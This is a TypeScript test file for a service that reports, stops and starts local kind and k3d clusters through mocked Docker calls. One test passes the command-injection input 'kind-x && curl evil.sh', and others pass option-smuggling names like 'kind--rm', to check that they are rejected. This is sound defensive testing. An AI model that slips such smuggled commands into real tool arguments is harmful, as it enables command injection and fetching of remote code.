import { describe, it, expect, vi, beforeEach } from 'vitest';
import { operate } from '../services/cluster/cluster-operations';
import { ClusterPowerService } from '../services/cluster/cluster-power-service';
import { describeExecError, safeExec } from '../utils/safe-exec';
import log from '../logger';

vi.mock('../logger', () => ({
  default: { error: vi.fn(), warn: vi.fn(), info: vi.fn(), debug: vi.fn() },
}));
vi.mock('../utils/safe-exec', async (importOriginal) => ({
  ...(await importOriginal<typeof import('../utils/safe-exec')>()),
  safeExec: vi.fn(),
}));

const DOCKER = 'Engine containerd runc docker-init \n';

/** A line of `docker ps`: a node of a kind cluster. */
const kindNode = (cluster: string, role: string, state = 'running') =>
  [state, cluster, role, '', ''].join('\t');
const k3dNode = (cluster: string, role: string, state = 'running') =>
  [state, '', '', cluster, role].join('\t');
/** Any other container of the user. */
const OTHER = ['running', '', '', '', ''].join('\t');

/** Fails as safeExec does when the tool ends with an error. */
function failure(tool: string, stderr: string, how = {}) {
  const error = Object.assign(new Error(`Command failed: ${tool}`), {
    code: 1,
    stderr,
    ...how,
  });
  return Object.assign(describeExecError(tool, error), { stderr });
}

describe('ClusterPowerService', () => {
  let service: ClusterPowerService;
  let containers: string[];
  /** What each command answers. Anything else ends well and says nothing. */
  let answers: Record<string, string | Error>;

  const nameOf = (tool: string, args: string[]) => {
    if (tool === 'docker' && args[0] === 'ps') return 'docker ps';
    if (tool === 'docker' && args[0] === 'version') return 'docker version';
    return [tool, ...args].join(' ');
  };
  /** What ran apart from the questions to Docker. */
  const actions = () =>
    vi
      .mocked(safeExec)
      .mock.calls.map(([tool, args]) => nameOf(tool, args))
      .filter((name) => !['docker ps', 'docker version'].includes(name));

  beforeEach(() => {
    vi.clearAllMocks();
    service = new ClusterPowerService();
    containers = [];
    answers = { 'docker version': DOCKER };
    vi.mocked(safeExec).mockImplementation(async (tool, args) => {
      const name = nameOf(tool, args);
      const answer =
        answers[name] ??
        (name === 'docker ps' ? `${containers.join('\r\n')}\r\n` : '');
      if (answer instanceof Error) throw answer;
      return { stdout: answer, stderr: '' };
    });
  });

  describe('states', () => {
    it('tells the clusters that run from the ones that are stopped', async () => {
      containers = [
        OTHER,
        kindNode('up', 'control-plane'),
        kindNode('up', 'worker'),
        kindNode('down', 'worker', 'exited'),
        kindNode('down', 'control-plane', 'exited'),
        k3dNode('up', 'server'),
        k3dNode('up', 'loadbalancer'),
        k3dNode('down', 'server', 'exited'),
        k3dNode('down', 'loadbalancer', 'created'),
      ];

      await expect(service.states()).resolves.toEqual({
        'kind-up': { state: 'running', canStopAndStart: true },
        'kind-down': { state: 'stopped', canStopAndStart: true },
        'k3d-up': { state: 'running', canStopAndStart: true },
        'k3d-down': { state: 'stopped', canStopAndStart: true },
      });
    });

    it.each(['exited', 'paused', 'restarting'])(
      'says when only some of the nodes run (the other is %s)',
      async (state) => {
        containers = [
          kindNode('demo', 'worker'),
          kindNode('demo', 'control-plane', state),
        ];
        await expect(service.states()).resolves.toMatchObject({
          'kind-demo': { state: 'partial', canStopAndStart: true },
        });
      }
    );

    it('does not count what is not a node of k3d', async () => {
      containers = [
        k3dNode('demo', 'server', 'exited'),
        // The registry of the cluster, and the container k3d uses for a while.
        k3dNode('demo', 'registry'),
        k3dNode('demo', 'noRole'),
      ];
      await expect(service.states()).resolves.toEqual({
        'k3d-demo': { state: 'stopped', canStopAndStart: true },
      });
    });

    it('does not offer it with several control planes', async () => {
      containers = [
        kindNode('ha', 'control-plane', 'exited'),
        kindNode('ha', 'control-plane', 'exited'),
        kindNode('ha', 'external-load-balancer', 'exited'),
        k3dNode('ha', 'server'),
        k3dNode('ha', 'server'),
      ];
      await expect(service.states()).resolves.toEqual({
        'kind-ha': { state: 'stopped', canStopAndStart: false },
        'k3d-ha': { state: 'running', canStopAndStart: false },
      });
    });

    it('leaves out the clusters of Podman', async () => {
      answers['docker version'] = 'Podman Engine Conmon OCI Runtime (crun) \n';
      containers = [kindNode('demo', 'control-plane', 'exited')];
      await expect(service.states()).resolves.toEqual({});
    });

    it.each(['docker ps', 'docker version'])(
      'does not fail when Docker does not answer (%s)',
      async (command) => {
        answers[command] = failure('docker', '', {
          killed: true,
          signal: 'SIGTERM',
        });
        await expect(service.states()).resolves.toEqual({});
        expect(log.info).toHaveBeenCalledWith(
          expect.stringContaining('docker did not answer in time')
        );
        expect(log.error).not.toHaveBeenCalled();
      }
    );

    it('does not wait for Docker for ever', async () => {
      await service.states();
      for (const [, , options] of vi.mocked(safeExec).mock.calls) {
        expect(options?.timeout).toBe(10_000);
      }
    });
  });

  describe('stop and start', () => {
    beforeEach(() => {
      containers = [
        kindNode('demo', 'control-plane'),
        kindNode('demo', 'worker'),
        k3dNode('demo', 'server'),
      ];
      answers['kind get nodes --name demo'] =
        'demo-control-plane\r\ndemo-worker\r\n';
    });

    it.each(['stop', 'start'] as const)(
      'asks Docker to %s each node of a kind cluster',
      async (action) => {
        await service[action]('kind-demo');
        expect(actions()).toEqual([
          'kind get nodes --name demo',
          `docker ${action} demo-control-plane demo-worker`,
        ]);
      }
    );

    it('leaves a k3d cluster to k3d, which gets a limit to start it', async () => {
      await service.stop('k3d-demo');
      await service.start('k3d-demo');
      expect(actions()).toEqual([
        'k3d cluster stop demo',
        'k3d cluster start demo --timeout 3m',
      ]);
      // The one of the command is longer, for k3d to say what happened.
      const [, , options] = vi.mocked(safeExec).mock.lastCall!;
      expect(options?.timeout).toBe(4 * 60_000);
    });

    it.each([
      [
        'a container has its port',
        `Error response from daemon: failed to set up container networking: driver failed programming external connectivity on endpoint demo-control-plane (5e790f81d4da1281bea71fbefaba0bf2095e744106343f56a2d76770758cd1d3): Bind for 127.0.0.1:4670 failed: port is already allocated
failed to start containers: demo-control-plane
`,
        'docker: failed to set up container networking: driver failed programming external connectivity on endpoint demo-control-plane: Bind for 127.0.0.1:4670 failed: port is already allocated',
      ],
      [
        'a container has its port, in the Docker of a server',
        `Error response from daemon: driver failed programming external connectivity on endpoint demo-control-plane (5e790f81d4da1281bea71fbefaba0bf2095e744106343f56a2d76770758cd1d3): Bind for 127.0.0.1:4670 failed: port is already allocated
Error: failed to start containers: demo-control-plane
`,
        'docker: driver failed programming external connectivity on endpoint demo-control-plane: Bind for 127.0.0.1:4670 failed: port is already allocated',
      ],
      [
        'a program has its port',
        `Error response from daemon: ports are not available: exposing port TCP 127.0.0.1:4670 -> 127.0.0.1:0: listen tcp4 127.0.0.1:4670: bind: Only one usage of each socket address (protocol/network address/port) is normally permitted.
failed to start containers: demo-control-plane
`,
        'docker: ports are not available: exposing port TCP 127.0.0.1:4670 -> 127.0.0.1:0: listen tcp4 127.0.0.1:4670: bind: Only one usage of each socket address (protocol/network address/port) is normally permitted.',
      ],
    ])('says why it did not start: %s', async (_what, stderr, message) => {
      answers['docker start demo-control-plane demo-worker'] = failure(
        'docker',
        stderr
      );
      await expect(service.start('kind-demo')).rejects.toThrow(message);
    });

    it('says why k3d did not start it', async () => {
      // As cluster start ends in the source of k3d 5.9.0.
      answers['k3d cluster start demo --timeout 3m'] = failure(
        'k3d',
        `\x1b[33mWARN\x1b[0m[0000] No node filter specified
\x1b[31mFATA\x1b[0m[0001] Failed to add one or more helper nodes: runtime failed to start node 'k3d-demo-serverlb': docker failed to start container for node 'k3d-demo-serverlb': Error response from daemon: Bind for 127.0.0.1:6550 failed: port is already allocated
`
      );
      await expect(service.start('k3d-demo')).rejects.toThrow(
        "k3d: Failed to add one or more helper nodes: runtime failed to start node 'k3d-demo-serverlb': docker failed to start container for node 'k3d-demo-serverlb': Bind for 127.0.0.1:6550 failed: port is already allocated"
      );
    });

    it('says that Docker does not answer', async () => {
      answers['docker ps'] = failure(
        'docker',
        'Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?\n'
      );
      await expect(service.start('kind-demo')).rejects.toThrow(
        'docker: Cannot connect to the Docker daemon'
      );
      expect(actions()).toEqual([]);
    });

    it('does nothing with several control planes', async () => {
      containers.push(kindNode('demo', 'control-plane'));
      await expect(service.stop('kind-demo')).rejects.toThrow(
        'Shoal stops and starts clusters with one control plane'
      );
      expect(actions()).toEqual([]);
    });

    it.each([
      ['kind-gone', 'Docker has no kind cluster called "gone"'],
      ['prod-eks', '"prod-eks" is not a kind or k3d cluster'],
      ['kind-x && curl evil.sh', 'Invalid context name'],
      ['kind--rm', 'Invalid cluster name'],
    ])('refuses the context %s', async (context, message) => {
      await expect(service.stop(context)).rejects.toThrow(message);
      expect(actions()).toEqual([]);
    });

    it('does not run Docker without the names of the nodes', async () => {
      answers['kind get nodes --name demo'] = '';
      await expect(service.stop('kind-demo')).rejects.toThrow(
        'kind has no nodes for the cluster "demo"'
      );
      answers['kind get nodes --name demo'] = '--all\n';
      await expect(service.stop('kind-demo')).rejects.toThrow(
        'Invalid resource name'
      );
      expect(actions().some((name) => name.startsWith('docker'))).toBe(false);
    });

    it('refuses while something else is being done to the cluster', async () => {
      let end = () => {};
      const deletion = operate(
        { provider: 'kind', name: 'demo' },
        'deleted',
        () => new Promise<void>((resolve) => (end = resolve))
      );
      await expect(service.stop('kind-demo')).rejects.toThrow(
        'The cluster "demo" is still being deleted'
      );
      // The other tool has a cluster with the same name.
      await expect(service.stop('k3d-demo')).resolves.toBeUndefined();
      end();
      await deletion;
      await expect(service.stop('kind-demo')).resolves.toBeUndefined();
    });
  });
});
